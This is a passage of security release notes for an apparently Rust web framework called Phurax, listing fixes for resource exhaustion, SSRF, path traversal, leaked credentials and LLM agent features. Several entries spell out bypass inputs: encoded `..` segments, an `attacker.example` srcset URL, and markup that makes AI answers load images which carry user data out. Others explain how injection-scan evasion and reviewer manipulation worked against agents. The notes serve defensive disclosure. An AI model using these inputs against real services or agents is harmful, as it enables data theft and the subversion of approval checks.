  `/W` code, so one shared array named by K pairs costs K times its length, and builds the map
  again on every page that selects the font; the PDF work budget counted the shared array once
  (a 25 KB file took 300 MB under a 64 MiB budget). Each entry is now held at 40 bytes and charged
  at 64 bytes of work per build, and documents over `max_pdf_work_bytes` are refused before the
  parser runs.
- LLM: a streamed answer of `[<b> [<b> …` with personal data put back made the stream move its
  cut back one `[` per round and read every tag each round, quadratic in the held text. The cut now
  settles in linear steps.
- LLM: with `[mcp_clients.<name>] as_user = false` all callers of all tenants shared one remote
  `Mcp-Session-Id`, so state a server keeps per session passed between tenants. Each caller (tenant
  and subject) now gets its own session; calls still go out with the application's identity.
- LLM: assistant text an AG-UI client sends back reached the auto-approval reviewer as part of
  what the user asked, against the rule that it never sees anything but the user's own words. It is
  now kept apart in the user turn: the model still gets it as unverified earlier replies, the
  reviewer only the user's text.
- LLM: the answer guard judged each string of a JSON answer alone. A string ending in an unfinished
  tag (`… <video`) passed, and an application joining it with the next string
  (`poster=https://…/?d=…>`) rendered a tag that loads from any host. A string that ends inside an
  image, tag, link or definition is now withheld from where that begins, as a stream holds it back,
  and a string beginning with a link that reads as an image after a `!` is withheld too.
- LLM: `[llm.approvals] store = "redis"` had no bound on paused runs; any caller could keep
  pausing runs until Redis ran out of memory. It now has the memory store's bounds (100 waiting
  calls and 16 MiB per caller, 10 000 and 256 MiB in all, the fair share past half full) for all
  instances together, checked and stored by one script.
- LLM: 100 callers at their own bound of 100 waiting tool calls (or 16 at 16 MiB) filled the
  memory approval store for everybody. Past half full a caller that already waits now gets a share
  of the room left that shrinks as the store fills; a caller without waiting calls still pauses.
- HTTP/3: a `HEADERS` frame (or a frame of an unknown type) was read into memory in full before
  `max_header_bytes` was checked, so one anonymous client that declared a 1 GiB frame and sent
  filler grew the server by hundreds of MiB per stream until `http.header_read_timeout_secs`. A
  frame other than `DATA` on a request or the control stream that declares more than
  `max_header_bytes` is now refused from its length, before it is buffered (`STOP_SENDING` and
  `RESET_STREAM` with `H3_EXCESSIVE_LOAD`).
- HTTP/3: the QUIC listener kept quinn's unbounded connection receive window, so a client could
  have far more unread request data held per connection than over HTTP/2. It now grants 1 MiB per
  stream and 2 MiB per connection ahead of what the server has read.
- mTLS: a changing request with a client certificate and neither `Sec-Fetch-Site` nor `Origin`
  still passed when it carried no cookie, so a cross-site form post from an old browser that sends
  neither header ran as the certificate's client. Such a request is now refused (`403`) also when
  its `User-Agent` names a browser (`Mozilla/…`, `Opera/…`); service clients are not affected.
- WebSocket tickets carried the permissions `[auth.permissions]` had added when they were issued,
  and redemption did not map again, so with `ticket_store = "redis"` a ticket issued before a
  restart with a reduced mapping still opened a socket with the removed permission. Tickets now
  carry the principal without the mapped permissions, and the mapping in force on redemption adds
  them.
- Idempotency: about a hundred accounts at their share filled the memory store, and every new
  `Idempotency-Key` then got `503` for `ttl_secs`. Past half of the store, the shares of callers
  that hold keys (and of anonymous networks, past half of the anonymous half) now shrink with the
  room left: heavy callers get `429` first, a caller holding nothing still gets a key, and no kept
  key is evicted.
- WebSockets: about 500 accounts at their share of 20 unused tickets filled the memory ticket
  store (10,000), and every user's ticket then got `503`. A ticket into a full store now ends the
  oldest unused ticket of the principal holding the most (`TicketStore::put_for`).
- Passkeys: registered passkeys and their user records (kept 400 days) shared the memory session
  store's `max_sessions` with sessions, so accounts registering many passkeys could refuse every
  login. The memory store keeps them apart under their own bound (`SessionStore::put_record`).
- Sessions: about a thousand accounts at their per-subject share (100) filled the memory session
  store, and every later login got `503`. A login into a full store now ends the oldest session of
  the subject holding the most (at least two more than the one logging in).
- Audit trail: strings of a queued event (a request path, a message: chosen by the client) are cut
  to 2048 bytes before the event waits for the writer, as the security event stream does, so the
  65,536-event queue no longer holds megabytes per event.
- LLM: a renderer drops a Markdown reference definition, and with it the `>` the answer guard read
  as the end of a tag; the browser then read a following `</div …>`, `<!-- … -->` or `<? … ?>` as
  the rest of that tag and loaded an attribute such as `background=` from any host. Their
  attributes are now judged like a start tag's. A lone CR now ends a line for the guard's
  block-quote check as it does for every renderer, so a `>` after it no longer hides the rest of a
  tag (nor lets the personal-data restore put a caller's value into it). The restore ends a
  `<style>` element only where a browser does (`</stylex>` no longer counts) and keeps placeholders
  in a `<script>` element up to the end of the answer.
- LLM: the answer guard read HTML tags in the raw Markdown. A Markdown renderer ends an HTML block
  at a blank line, a list item end or a comment line and renders the following text as Markdown
  (escaping or decoding quotes), so an attribute the guard had read inside a quoted value, such as
  `background=` on `<table>`, became a real attribute and loaded an image from any host with the
  default settings. A tag whose quoted attribute value runs across lines is now withheld, and the
  personal-data restore keeps placeholders after such a tag, so a caller's value is no longer put
  back inside an attribute the browser reads.
- LLM: `srcset`/`imagesrcset` are split as the HTML spec does (a URL runs to ASCII whitespace,
  trailing commas dropped), and image URLs with a user name or password are refused.
  `https://<allowed>,@attacker.example/…` and forms with Unicode spaces (U+00A0, U+2028 …) no
  longer pass as an allowed `image_hosts` entry.
- LLM: placeholders inside `<style>` and `<script>` text are no longer restored, so escaped CSS
  `url()` cannot carry the caller's personal data out (relevant with `answer_guard = "off"`).
- LLM: tool names and call ids chosen by the model are cut to 64 characters and cleaned of control
  characters and line separators before they are recorded in spans, so they cannot forge lines in
  text logs.
- LLM: the docs no longer claim that text a tool returned cannot approve anything; it can reach
  the auto-approval reviewer through arguments the model writes. Use `mode = "human"` for calls
  that must not be argued into.
- REST client: `encode_segment` treats percent-encoded dots (`%2e%2e`, `.%2E`, `%252e%252e`) as
  `.`/`..` parts and encodes their `/` and `\` twice (`%2e%2e/x` → `%252e%252e%252Fx`); before, a
  proxy that decodes once passed a step out of `base_url` to a backend that resolves dot segments.
  A segment that is `%2e%2e` after one decode is refused (`400`).
- Sessions: an identity-provider outage no longer logs out cookie sessions. While its signing keys
  cannot be fetched, or its token endpoint answers 5xx, 429 or no token response, requests with the
  session get `503` and the session stays; in the 5 s after a failed key fetch the cached keys of
  the last good fetch stay usable. Only a token the current keys refuse, or a refused refresh, ends
  the session.
- Sessions: a nameless cookie whose value spells a `__Host-`/`__Secure-` cookie
  (`=__Host-phurax-login=…`, planted from a sibling subdomain) makes the login-state and session
  cookies count as absent, as a cookie sent twice already did.
- HTTP: `http.refused` reports key IPv6 clients by their `/64` network
  (`http.rate_limit.ipv6_prefix`), so one network can no longer fill the table and hide other
  clients' refusals; past 10,000 clients a minute, further clients share one event a minute
  (`overflow = true`) whose `left_out` counts them instead of dropping them uncounted.
- TLS: `[server.tls] client_ca_file` is read again every `reload_secs` also without
  `client_crl_files`, so a removed root stops admitting its client certificates without a restart
  (also on open connections and over HTTP/3); the HTTP/3 listener reloads `cert_file`/`key_file`
  as the TCP listener does.
- Security events: events that name no caller (a public `#[audited]` endpoint called anonymously)
  queue in the cheap half with the failures, as the audit trail counts them; a flood of them from
  many networks no longer pushes out logins and account changes while the collector is backlogged.
- Webhooks: without Redis, each incoming receiver remembers at most its share of the 100,000 replay
  ids, so one sender's flood of signed deliveries no longer makes every other receiver answer `401`.
- Cache: `#[cached(store = "redis")]` no longer compiles with an `Option<Option<_>>` parameter,
  whose JSON key cannot tell `None` from `Some(None)`; the docs also name untagged enums.
- Knowledge: pdf-extract parses a simple font's CFF program (`/FontFile3 /Subtype /Type1C`) and
  expands its charset and encoding each time a page selects the font by a name, and the PDF work
  budget did not count this. Each build is now charged from the program's header (32 KiB plus 2
  bytes per glyph and 8 per encoding code; an unreadable program as the largest), and documents
  over `max_pdf_work_bytes` are refused before the parser runs.
- CLI: `pki issue` also warns when `ca.key` is not ignored by git or git cannot tell (before: only
  when tracked); the `threat-model` control for approval-gated agents names `mode = "auto"`
  (reviewer model, the default) and `mode = "human"` instead of claiming every call waits for a
  person.
- CLI: `sbom` and `audit` checked only the nearest `Cargo.toml` (and in `audit` `Cargo.lock`) for
  symbolic links, but cargo also reads the lockfile, member and path-dependency manifests and a
  workspace root above the start directory, follows links there and quotes a line of the target in
  its error, which the CLI passed on. Before cargo runs, every file it will read must now be a
  regular file inside the checkout reached without a link (also with `--checkout-config`), and a
  failed cargo run is reported by its first `error:` line only.
- CLI: `pki issue` reads `ca.crt` and `ca.key` only as regular files of at most 4 MiB and warns
  when git tracks `ca.key`; `pki ca`/`issue` refuse to write a key into a git work tree when git
  cannot tell whether it ignores it (a warning with `--allow-unignored`).
- CLI: the `.dockerignore` check of `pki` reads `[…]` classes, `\` escapes and comments as Docker
  does; a negation such as `!pki/[c]a.key` put the key back into the build context unnoticed.
  Syntax it cannot follow never counts as excluding the key.
- CLI: `kube` NetworkPolicies admit only pods of the own namespace plus `--ingress-namespace` and
  the new `--allow-namespace` (was: every pod in the cluster, which reached `/q/metrics`);
  `--allow-all-namespaces` restores the open policy, and `--host` needs `--ingress-namespace`.
- CLI: `api-diff --check` fails on stale `[api_diff.accept]` keys (they re-accepted the same change
  unreviewed when it came back), counts a longer rate-limit window with a larger burst
  (`60/min` to `3600/h`) as a security change instead of tightened, and treats a new or changed-to
  `#[signed_url]` endpoint as a security change instead of compatible. Its text report writes
  baseline text with control characters escaped.
- CLI: `skill` reads an existing `SKILL.md` only as a regular file of at most 4 MiB; the cargo hint
  lists checkout config paths escaped; new projects' `.gitignore` ignores `.env.*` (except
  `.env.example`) like their `.dockerignore`; SBOM components of local crates (members, path
  dependencies) no longer get a crates.io `pkg:cargo` purl (property `phurax:source = path`), other
  registries and git dependencies get a `repository_url`/`vcs_url` qualifier.
- Examples: the example image's binary, `phurax.toml`, migrations and `/app` belong to root and
  are read-only for the runtime user (were owned by `nonroot`).
- Passkeys: a running passkey session kept the roles, tenant and permissions of its own passkey
  login until its `max_age` (8 h), even after a newer identity-provider login had demoted the user
  or moved them to another tenant. Passkey sessions now read the user's current snapshot on every
  request, and `principal_still_valid` reports a passkey principal whose roles, tenant or
  permissions changed since as ended, so paused work (agent approvals) does not run with the old
  rights.
- OIDC: without `[auth.session]`, the ID-token check (`id_token_clients`) is off by default, so the
  ID token of an app registered with the API's audience as its client id passes as an access
  token. Outside dev/test every provider whose check is off only because the key is unset is now
  named in a startup warning; setting `auth.oidc.id_token_clients` (or
  `auth.oidc.issuers.<name>.id_token_clients`) to the client ids, or `[]`, silences it.
- Config: the Dev UI masked secrets by key name only and showed keys such as `app.hmac`,
  `app.signing`, `*_salt`, `pepper`, `sentry.dsn`, `headers.authorization`, `headers.cookie` or
  `connection_string`. These names now count as secret too (also as URL query parameter names).
- Errors: the `error_id` of a 5xx problem body was the server time in milliseconds and a
  process-wide counter of server errors. It is now 128 random bits (32 hex digits); the log line
  carries the same id.
- REST client: a request that carries a body, the client's token or a header other than the
  CORS-safelisted ones (an API key, a session id) follows redirects only inside its own origin.
  reqwest drops only `Authorization` and `Cookie` on a host change and resends 307/308 bodies, so
  such headers and bodies reached any host a redirect named, also through the remote MCP and A2A
  clients. A redirect to another origin is now refused (`400`).
- REST client: segments that servers treat as `.` or `..` are refused in a named client's paths,
  absolute URLs and redirects: with `;` path parameters (`..;`, stripped by Tomcat, Jetty and
  Spring) or with spaces or control characters around them (`..%20`, `..%00`). `encode_segment`
  encodes their `;`, spaces and control characters twice (`..;` → `..%253B`).
- REST client: the default `RestClient`, which reaches any host, no longer presents the client
  certificate of `[rest_client.tls]`; it takes only its `ca_cert`. Named clients still inherit the
  whole section.
- OpenTelemetry: the exporter follows no redirects. Before, a redirect carried the collector
  credentials of `OTEL_EXPORTER_OTLP_HEADERS` and 307/308 batches to another host, also from
  `https` to `http`. Phurax now always builds the exporter's client, with `otel.timeout_secs` as
  its timeout (the client for a non-default `[network]` had none).
- OpenTelemetry: the prod check for plaintext collectors reads the endpoint's host with the URL
  parser reqwest uses. `http://collector.example\@127.0.0.1` passed as a localhost endpoint
  while the export went to `collector.example`; an endpoint that does not parse is refused.
- Observability: in prod `/q/metrics` answers `404` to everyone unless `metrics.token`,
  `metrics.allow_private_peers = true` or `metrics.public = true` is set; the start logs a warning
  naming the three keys. Before, any direct peer with a private address got the metrics, and
  behind a source-NAT hop that adds no forwarding header (a cloud load balancer, a node port)
  every internet client is one. In-cluster scrapers without a token need
  `allow_private_peers = true`.
- mTLS: the principal of a client certificate carries the certificate's thumbprint as
  `cnf.x5t#S256`, so a WebSocket ticket issued to it opens a socket only on a connection with the
  same certificate. Before, a leaked unused ticket stood in for the service's key.
- mTLS: a changing request with a `Cookie` but neither `Sec-Fetch-Site` nor `Origin` is refused
  with `403` when its certificate names a client; services without cookies are not affected.
- WebSockets: ticket redemption asks the application's `CredentialChecks`; a ticket issued before
  a logout or an API key revocation gets `401` (new `WsTickets::credential_checks`).
- HTTP: the rate-limit health exemption (per IP and per principal) and the load-shedding
  exemptions compare the template of the matched route, not the raw path. `/q/health/…` that
  reached an application route with parameters, a catch-all or the fallback ran without limits.
- HTTP: behind `trusted_proxies`, a byte that is not text in the client-written part of
  `X-Forwarded-For` no longer makes `ClientIp` the proxy's address; the header is split as bytes
  and each entry parsed on its own (`X-Forwarded-Proto` / `Forwarded` the same way).
- Uploads: the streaming markup check of text files carries a tag name still open at the end of a
  chunk, so namespaced elements with long prefixes split across chunks are refused (`415`).
- Uploads: `file_name` documents that its extension may contradict the checked type; new
  `Upload::safe_file_name()` and `Saved::safe_file_name()` add the type's extension (`x.html.gif`).
- Rate limits: a memory store full of as many owners as counters drops an old counter below half
  its limit (else the oldest) instead of counting all new clients of a scope in one shared counter
  that locked them out with `429`. `MAX_OVERFLOW` is deprecated and unused.
- Rate limits: a request refused by `per_principal` no longer counts toward `per_tenant`, so one
  member cannot lock the rest of its tenant out.
- Rate limits: principals that an endpoint attaches after the global layers (a redeemed
  WebSocket ticket, a signed link's subject) are counted against `per_principal`/`per_tenant`.
- Signed URLs: the link's principal carries `"auth": "signed_url"`; `phurax::web::via_signed_url`
  tells it from a login.
- gRPC: the elements of repeated and map fields of a decoded request message may take at most 32
  times the message limit in memory (at least 1 MiB); empty sub-messages (two bytes each) could
  make a 1 MiB message allocate hundreds of MiB.
- OpenAPI: in prod `/q/openapi` answers `401` without a logged-in principal; `openapi.public =
  true` publishes it again (dev and test stay public). **Breaking** for prod clients that fetch
  the document anonymously (and for Swagger UI turned on in prod).
- TLS: the crypto inventory (`verify --quantum`, CBOM) reads ML-DSA from the first certificate's
  `subjectPublicKeyInfo` and requires every certificate in the file to be signed with ML-DSA;
  before, a classical key signed by an ML-DSA CA counted as quantum-safe.
- Idempotency: anonymous callers from about ten networks filled the default memory store, so every
  caller's new keys got 503 for `ttl_secs`. All anonymous callers together now hold at most half of
  it (further anonymous keys get 429, reason `anonymous_share`); the other half stays for
  authenticated callers.
- Idempotency: the Redis store bounded keys per caller but not bytes, per caller or in total. It now
  applies `max_memory_bytes_per_caller` and the network byte share, and holds at most
  `http.idempotency.max_redis_bytes` (default 1 GiB, anonymous callers half; `0`: no bound): past
  that new keys get 503, and a response that does not fit is sent but not kept.
- Idempotency: a completion that failed for a moment, or came after the running claim expired, left
  the short claim to expire, so a retry ran the request again. The outcome is now recorded in its
  own task, retried on store errors and checked; a lost claim is stored as a new key if still free.
- Idempotency: `#[idempotent]` (also `required`) ran anonymous requests with a key unscoped when no
  client address was known (a custom server without `ConnectInfo`). They now get 503.
- Idempotency: keys of principals are scoped to their identity source (API key authenticator, token
  issuer, client certificate) besides tenant and subject, so the same subject from two sources
  never shares keys. Keys in flight during the upgrade start fresh once.
- Idempotency: a replay dropped the handler's `Content-Disposition`, `Content-Security-Policy` and
  `Cache-Control`. They are now kept and replayed.
- Namespace: without `app.store_secret`, sessions, passkeys and WebSocket tickets in Redis were only
  bound to the namespace, and prod only warned. Prod now refuses to start then; set
  `PHURAX_APP__STORE_SECRET`, or `app.allow_store_without_secret = true` for a Redis only this
  application can write.
- API keys: a flood of unknown key ids flushed the lookup cache, verified keys included. Found keys
  and unknown ids are now cached apart; misses only evict misses.
- Audit trail: accounts colluding at their per-caller share could fill the queue and drop other
  callers' actions without naming them. Events of callers now take at most the half of the queue
  refusals leave (`PRINCIPAL_EVENTS`), an eighth of it kept for callers with fewer than 4 events
  waiting, and events dropped because the queue is full are counted under their caller.
- Fault tolerance: `#[circuit_breaker]` (one per method, shared by all callers) counted 500s that
  the input caused, so a caller could open it for everyone. Database constraint and data
  violations (SQLSTATE 22/23) and JSON that does not parse are no longer counted or retried.
- Cache: `cache::invalidate` returned `true` when the Redis generation bump or delete failed, so
  stale values could outlive a reported invalidation. It now returns `false` then.
- Security events: actions ending in `failed` were reported as `Success`, unlike in the audit
  trail. They are now failures, and both lists name `passkey.cloned`.
- Webhooks: a signature does not name its receiver, so two incoming receivers with one secret
  accept each other's deliveries. The start now warns when receivers share a secret or key.
- Encryption: a hybrid key without `verify_key` opened values anyone with its public key sealed,
  also next to an authenticating primary. Such a key now stops the start unless it sets
  `allow_unsigned = true` (migration window).
- Pagination: cursors were bound to the route template only, so a cursor of `/projects/a/items`
  continued `/projects/b/items` or another filter. They are now bound to the concrete path and the
  other query parameters (in any order).
- gRPC: with reflection off (prod default), Health/Check told which services exist. Named services
  now get `NOT_FOUND` (`SERVICE_UNKNOWN` from Watch) unless `[grpc] health_by_service = true`.
- Test servers: the DNS-rebinding Host guard applied to dev but not test servers, where
  `TestIdentity` trusts a header. Test servers on localhost now refuse other hosts too (in-process
  requests without `Host` still work).
- Outbox: a message no longer overtakes an older one. Before, the rows after a failed message were
  sent while it waited for its retry, and a second relay sent the rows behind the ones a first
  relay held (`SKIP LOCKED`, `READPAST`, MongoDB leases). Each backend now reads the oldest pending
  ordered rows after it claims a batch, and sends an ordered row only while it is one of them.
  Rows given up after `max_attempts` no longer hold the others back. Webhooks, mails and tasks stay
  independent. Outbox topics that match the relay's own prefixes in any case
  (`PHURAX.MAIL`, `Phurax.Tasks.…`) are refused with `400`.
- Database: pooled sessions no longer pass session state to the next request. PostgreSQL
  connections are reset when they go back to the pool (`RESET ALL`,
  `SET SESSION AUTHORIZATION DEFAULT`, `CLOSE ALL`, `UNLISTEN *`, advisory locks, `DISCARD
  TEMP`/`SEQUENCES`; sqlx's prepared statements are kept). Oracle sessions that ran hand-written
  SQL (`with_connection`, `tx.with`) are dropped from the pool. `db.reset_sessions = false` turns
  both off. MySQL connections are still not reset (documented).
- Audit trail: a record after a chain's stop record now fails verification. Before, it was only
  reported as an unsigned tail plus a missing stop record (warnings without `--complete`).
- Core: the `find`/`order_by` clause check refuses a PostgreSQL dollar quote whose tag starts with
  any non-ASCII character (`$€$`, emoji, non-ASCII digits). Before, it refused only alphabetic
  ones, so such a tag could hide a quote and a `)` from the check.
- Messaging: `[messaging.kafka]` also refuses the librdkafka aliases `metadata.broker.list` and
  `auto.commit.enable`. Before, they bypassed the guard and overrode Phurax's settings.
- Messaging: the docs now state that idempotent consumers key on (consumer, topic, CloudEvents
  `source`, id). Every part of that key comes from the message, so all producers on a topic share
  one id space. Keep untrusted producers off the topic.
- LLM: a PII value put back into an answer is never one with a markup character (`< > " ' ` = [ ]
  \`, a leading `(` or trailing `)`); it stays a placeholder, and an own `[llm.pii] patterns` entry
  that can match one (`TICKET-\S+`, `.+`) is a startup error. Before, the answer guard ran on the
  placeholder text, so a restored value could open an `<img>` that sent the caller's e-mail out.
- LLM: `AgentReply::pending` and the answer kept for `approval_reply` show the waiting call's
  arguments and the reviewer's reason through the answer guard, like the streamed
  `AgentEvent::Approval` (which now guards the reason too); approvers still read the raw values
  with `pending_approval`.
- LLM: the auto-approval reviewer gets invisible and bidirectional control characters in the
  arguments escaped as `\uXXXX`; before, they were removed for the reviewer but reached the tool.
- LLM: in prod, an agent with `approve` tools logs a startup warning while `[llm.approvals] mode`
  is unset (default reviewer model); `mode = "auto"` silences it. The review rule says claims of
  pre-approval or urgency in the user's text are never a reason to allow a call.
- LLM: the four-eyes check also refuses an approver whose verified `email` claim matches the
  caller's, not only the same subject.
- LLM: two `#[agent]`s with the same type name are a startup error; agents are found by that name
  (approvals, policies, A2A, AG-UI).
- LLM: an agent runs at most `[llm] max_tool_calls_per_turn` (default 16, 1 to 1000) tool calls of
  one model turn; the others get an error result.
- LLM: calls without a tenant have budget keys of their own; before, they shared the budget of a
  tenant whose id is `-`. Their counters start from zero once after the upgrade.
- LLM: the SSE parser of provider streams searches each byte once and skips lines over 1 MiB;
  a long line cost quadratic CPU (12–49 s for 10 MiB).
- LLM: streams never cut a JSON web token or connection string in two inside a word longer than
  8 KiB; both halves went out unredacted where `chat()` withholds the token.
- LLM: streams redact a piece with the leaks found in all held text, withhold reference definitions
  to other hosts once an image went out, and withhold every image after such a definition went
  out, as the whole-answer guard does.
- LLM: remote MCP servers and A2A agents without `roles` and `as_user` log a startup warning, and in
  prod with `auth.oidc.tenant_claim` are a startup error unless the new `any_caller = true`.
- LLM: embedding replies must give each index once, and finite vectors of one length (the requested
  `dimensions`); before, a vector could be paired with the wrong text.
- LLM: the AI-BOM carries an agent's instructions only as SHA-256 and length; the new `[llm]
  aibom_prompts = true` writes the system prompts out as before.
- LLM: `extract` checks the decoded answer against the range, length and item constraints of the
  target type's schema, which structured output is not sent; an answer outside them is an error.
- AI guard: C0, DEL and C1 control characters (other than tab and line breaks) were neither
  removed nor counted, and one inside a word hid an override phrase from `scan` (and from
  `[knowledge] injection = "reject"`). They now count as invisible: `sanitize` removes them and
  `scan` reads phrases across them.
- AI guard: role markers (`system:`, `assistant:`) were found only directly after a line feed.
  Indentation, a lone CR, VT, FF, NEL, U+2028 or U+2029 before them hid them. Every one of those
  now ends a line for the scan, and white space at the start of a line is skipped.
- AI guard: the docs now say exactly what the injection scan finds (18 override phrases and 12
  role markers, also when disguised) and what it misses (reworded, translated or encoded
  instructions), in the guard, the knowledge module and the README.
- MCP: `[mcp] output_guard` defaulted to `"sanitize"`, which returns tool output, resources and
  prompts that look like an injection. In prod it now defaults to `"block"`, like
  `[llm] tool_output_guard`. Outside prod it stays `"sanitize"`. `output_guard = "sanitize"`
  restores the old behaviour in prod.
- MCP: the rate limit and the owner of open elicitation and sampling requests were keyed by the
  principal's subject only, so the same subject in another tenant or from another issuer shared
  them. The key now holds tenant, token issuer and subject.
- Knowledge: a panic of the PDF parser wrote pdf-extract's message, with raw strings and whole
  arrays from the file, to stderr past the quiet log subscriber (forged log lines, log volume).
  The parser now runs under `catch_unwind` with a panic hook that keeps parser panics off stderr
  (other panics go to the previous hook). The refusal is logged with the source location only.
- Knowledge: `max_pdf_work_bytes` was lowered only for a memory limit in the root cgroup files, so
  a systemd `MemoryMax`, a container in the host's cgroup namespace or a parent's limit left the
  1 GiB default. The process's own cgroup is now found through `/proc/self/cgroup` (v2 and v1),
  every level up to the mount counts, and so does the host's `MemTotal`.
- Knowledge: PDFs without a tenant skipped the per-tenant parse slot, so one uploader could hold
  both slots while every tenant's PDFs timed out. They now share one slot of their own.
- Knowledge: a document without `.tenant()` is read by every tenant, and the module doc read as if
  a tenant were part of every reader rule. With the new `[knowledge] multi_tenant` (default: on
  when `[auth]` configures a `tenant_claim`), a document needs `.tenant(&t)` or the new
  `.all_tenants()`, or it is refused. `multi_tenant = false` keeps the old sharing.
- GraphQL: a block string without its closing quotes no longer hides the brackets after it from
  the nesting check. The parser reads it as `""` followed by a one-line string, so deep list
  nesting behind it overflowed the worker's stack and ended the process; the check now ends
  strings where the parser does.
- Knowledge: the PDF work budget charges pdf-extract's simple-font builds (once per font name per
  page) and its width-map sort for every character without a width, and refuses simple fonts with
  more than 256 `/Widths`. It also charges a Form XObject's parse and every character it shows at
  every draw. A small PDF could keep a parser thread and its PDF slot busy for minutes after the
  timeout. Legitimate PDFs use somewhat more of the budget: under the 64 MiB budget of a 512Mi
  container, long text documents may now be refused; give the container more memory.
- LLM: a streamed answer whose redaction reopens more than 64 tags or images goes out with the rest
  of that piece defused; before, the next piece could complete a tag left open into one that loads
  from another host.
- LLM: the memory approval store keeps at most 100 waiting calls and 16 MiB per caller, 10 000 and
  256 MiB in all; a run that would pause beyond that ends with `429` (new
  `ApprovalStore::put_paused`, default `put`). Before, one caller could fill the instance's memory
  for 24 h.
- LLM: in prod, `[llm.approvals] store = "redis"` needs `app.store_secret` (start error; was a
  warning): without it, anyone who can write to the Redis could plant a paused run that runs a tool
  as any caller once approved. Sessions keep the warning. **Breaking** for that combination.
- LLM: a streamed agent run (AG-UI, `chat_streamed`) calls no tool after `principal.revalidate_at()`,
  including calls the model queued in the same turn; it ends with `401`.
- LLM: streams hold back as many bytes as the longest of the application's own keys, so a key
  longer than 48 bytes is never released in two pieces that each slip past the guard.
- LLM: remote MCP clients with `as_user = true` keep sessions for at most 4096 callers, like their
  tool definitions.
- AI: MCP `tools/call` answers a tool the caller cannot see in the same shape as an unknown one,
  also when the tool asks the client (before: an event stream gave the hidden tool away).
- AI: the prompt-injection guard removes every default-ignorable and bidi control character
  (U+061C, U+2065, U+206A–206F, U+FFF0–FFF8, U+1BCA0–1BCA3, U+E0080 and up were left in).
- Encryption: Erasure accepts only authenticated subject keys. With a hybrid key without
  `verify_key`, a database writer could plant a subject key it knew and read everything sealed for
  that subject later. **Breaking:** Erasure with a hybrid primary key needs `verify_key` (and
  `signing_key` where keys are created), or it does not start.
- Encryption: `reseal` refuses a value of a hybrid key without `verify_key` when the primary key
  authenticates, so a rotation cannot turn a planted unsigned value into an authentic one; the new
  `reseal_unverified` is the explicit opt-in for values the operator vouches for.
- OIDC: at a further identity provider (`[auth.oidc.issuers.<name>]`) an empty or blank tenant
  claim is no tenant (`403` on `Tenant`). Before, it became the tenant `oidc:<name>:`, shared by
  every tenant-less user of that provider.
- WebSockets: a ticket keeps the sender constraint of its token. For a certificate-bound token
  (`cnf.x5t#S256`) it is redeemed only on a connection that presents the same client certificate,
  and a DPoP-bound token (`cnf.jkt`) gets no ticket (`403`). Before, such a ticket was an unbound
  bearer credential for one handshake. **Breaking:** apps that issued tickets to DPoP-bound tokens
  get `403`; non-browser clients open the socket with the token and a DPoP proof.
- WebSockets: the memory ticket store keeps per-principal counts for at most `max_tickets`
  principals; beyond that, new principals get `503` like new tickets.
- Sessions: when pending logins and passkey challenges reach `max_sessions`, the oldest entry of
  the client address holding the most is dropped, in the memory and the Redis store. Before, the
  globally oldest was, so a flood from about 100 addresses kept every other user's login from
  completing.
- Metrics: in prod without `metrics.token`, `/q/metrics` is served only to direct requests: not
  HTTP/1.0 (nginx's default `proxy_pass`) and not from a peer in `http.rate_limit.trusted_proxies`,
  as for the Dev UI. A proxy on a private address that adds no forwarding header no longer exposes
  the metrics.
- Load shedding: a request that gave its slot back while its client's body stalled takes it again
  only within `max_in_flight`; its bytes wait for a free slot.
- gRPC: the whole-stream limit of a request stream (1024 × `http.max_body_bytes`) also counts what
  gzip messages decompress to. Calls refused for a missing token or missing rights
  (`UNAUTHENTICATED`, `PERMISSION_DENIED`, sent as HTTP 200) are reported as `http.refused` audit
  and security events like REST 401/403.
- Rate limits: only `/q/health` and paths below it are exempt from the per-client and
  per-principal limits; application routes such as `/q/healthz` are limited.
- Security events: strings longer than 2048 bytes (request paths, messages) are cut, so the queue's
  event limit also bounds its memory while the collector is down.
- OpenTelemetry: the prod check that the collector uses TLS (or this host) also applies when only
  `OTEL_EXPORTER_OTLP_METRICS_ENDPOINT` turns on export.
- REST client: a path cannot leave `base_url` through a backend that decodes `%2F`. `encode_segment`
  encodes the `/` and `\` of a value with a `..` part twice (`../x` → `..%252Fx`), and paths,
  absolute URLs and redirects with a segment that decodes to `.` or `..` are refused (`400`). The
  SSRF protection also refuses the Azure WireServer `168.63.129.16`.
- Databases: in prod the TLS checks of MongoDB, SQL Server and Oracle match PostgreSQL and MySQL.
  MongoDB reads `db.url` as the driver does (percent-encoded `tlsInsecure`/`tlsAllowInvalid*`/`tls`
  values, only lower-case `.sock` is a Unix socket); SQL Server `encrypt=false` /
  `trust_server_certificate=true` and Oracle `oracle://` / `ssl_server_dn_match=false` stop the
  start, and a rotated `db.url` with them is not applied, unless `db.allow_plaintext = true`.
  **Breaking** for prod apps with such URLs.
- Audit trail: the verifier refuses records with duplicate JSON keys and v1 records with fields v1
  writers never wrote. One caller takes at most 4096 places of the queue (`PER_PRINCIPAL`), and the
  `audit_trail.dropped` record names the callers whose events were dropped.
- Messaging: idempotent consumer records name the module and the topic, so two consumers with the
  same `Type::method` on different topics no longer skip each other's messages. A message handled
  before the upgrade and delivered again within `retention_hours` is handled once more.
- CLI: `audit`, `sbom`, `kube`, `add` and `pki` read a checkout's `deny.toml`,
  `deny.exceptions.toml`, `.cargo/audit.toml`, `Cargo.toml`, `phurax.toml` and `.dockerignore` only
  as regular files and refuse symbolic links. A TOML error in the tool configuration names line
  and column, not the line's content, so a checkout can no longer make them quote a local file into
  a CI log. Names and errors from the checkout are printed with control characters as visible
  escapes.
- CLI: the warning about an `[alias] phurax` that shadows `cargo phurax` also finds one in a file
  the cargo configuration pulls in with `include`. `pki` matches `.dockerignore` patterns in linear
  time. `api-diff` no longer drops a change that shares an id with another one, and `threat-model`
  treats `#[signed_url]` endpoints as public entry points.
- Knowledge: a build with `panic = "abort"` refuses PDF documents (with a startup warning). The
  PDF parser runs with its panics caught, which needs `panic = "unwind"`; with `abort` one hostile
  PDF that made the parser panic ended the whole process.
- Connections: while a request is open, only its request or response body moving counts against
  `http.idle_timeout_secs`. Before, any byte did, so HTTP/2 PING frames kept a connection whose
  response the client never accepted (flow-control window 0) open for as long as the client liked.
- Metrics: in prod `/q/metrics` is no longer public. With `[metrics] token` (16 characters or more)
  a scraper sends it as `Authorization: Bearer <token>`; without it only direct requests from
  loopback or private addresses (in-cluster and same-network scrapers, no forwarding proxy) get the
  metrics, others `404`. Before, anyone who could reach the port read the route inventory,
  upstream hosts and the refusal and leak counters. **Breaking:** an external scraper needs the
  token, or set `[metrics] public = true` for the old behaviour.
- Load shedding: a request gives its slot back while it waits for its client's body bytes and
